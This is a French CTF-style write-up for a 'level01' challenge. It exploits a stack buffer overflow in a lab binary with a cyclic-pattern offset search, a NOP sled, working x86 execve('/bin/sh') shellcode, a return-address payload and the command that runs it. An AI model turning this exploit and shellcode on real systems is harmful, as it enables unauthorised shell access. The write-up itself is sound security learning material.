# Level01 - Buffer Overflow + Shellcode

## Analyse

Buffer `local_54[64]` + `fgets(local_54, 100, ...)` → **débordement de 100 - 64 = 36 bytes minimum**.

---

## Étape 1 : Trouver l'offset avec cyclic pattern

**Cyclic pattern** : chaîne unique où chaque 4-byte chunk est distinct.
```
AaA0Aa1Aa2Aa3A...Ae5Ae6Ae7Ae8Ae9Af0...
```

**Génération** (200 bytes) :
```bash
python -c "import string; p=string.ascii_letters+string.digits; s=''.join([(p[i%len(p)]+p[(i+1)%len(p)]+p[(i+2)%len(p)]+p[(i+3)%len(p)]) for i in range(0,200,4)]); print(s[:200])"
```

**Finding offset** : Le register qui crash contient une valeur unique → `0x37634136`
```
>>> [AaA0Aa1Aa2Aa3A..., trouve 0x37634136 à position 80]
```

**Résultat** : **Offset = 80 bytes**

![alt text](image.png)

---

## Étape 2 : Construire le payload

### Composants

```python
shellcode = "\x90" * 40 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"
```

| Partie | But | Détail |
|--------|-----|--------|
| `\x90` × 40 | **Nopsled** | Instructions no-op pour accepter imprécision d'adresse |
| `\x6a\x0b...\xcd\x80` | **Shellcode** | `execve("/bin/sh", NULL, NULL)` (21 bytes) |
| `"A"` × padding | **Remplissage** | Compléter jusqu'à 80 bytes |
| `ret_addr` | **Return** | Adresse vers le nopsled (little-endian) |

### Calcul

- Shellcode = 40 + 21 = **61 bytes**
- Padding = 80 - 61 = **19 bytes** de 'A'
- Ret address = **4 bytes** (little-endian)
- **Total** = 61 + 19 + 4 = **84 bytes** (déborde de 20 bytes dans RBP/RIP)

### Construction

```python
raw_addr = 0xffffde00  # En plein milieu du nopsled

payload = shellcode + "A" * (80 - len(shellcode)) + struct.pack("<I", raw_addr)
```

**Little-endian** (`<I`) : `0xffffde00` → `\x00\xde\xff\xff`

---

## Étape 3 : Comprendre le shellcode

Bytecode x86 pour `execve("/bin/sh", NULL, NULL)` :

```asm
\x6a\x0b          push 11          ; syscall execve = 11
\x58              pop eax          ; eax = 11
\x99              cdq              ; edx = 0 (extension sign)
\x52              push edx         ; push NULL
\x68\x2f\x2f\x73\x68  push "//" + "sh"  (0x68732f2f = "//sh" reversed)
\x68\x2f\x62\x69\x6e  push "/bin"       (0x6e69622f = "/bin" reversed)
\x89\xe3          mov ebx, esp     ; ebx = ptr à "/bin/sh"
\x31\xc9          xor ecx, ecx     ; ecx = 0 (argv)
\xcd\x80          int 0x80         ; syscall
```

Résultat : lance `/bin/sh`

---

## Étape 4 : Exécution

**Important** : Lancer sans env (sinon adresses changent)

```bash
(python /tmp/script.py; cat) | env -i PWD=$PWD /home/users/level01/level01
```

| Partie | Rôle |
|--------|------|
| `python /tmp/script.py` | Génère le payload |
| `env -i PWD=$PWD` | Lance sans variables d'env |
| `; cat` | Garde le shell ouvert pour interagir |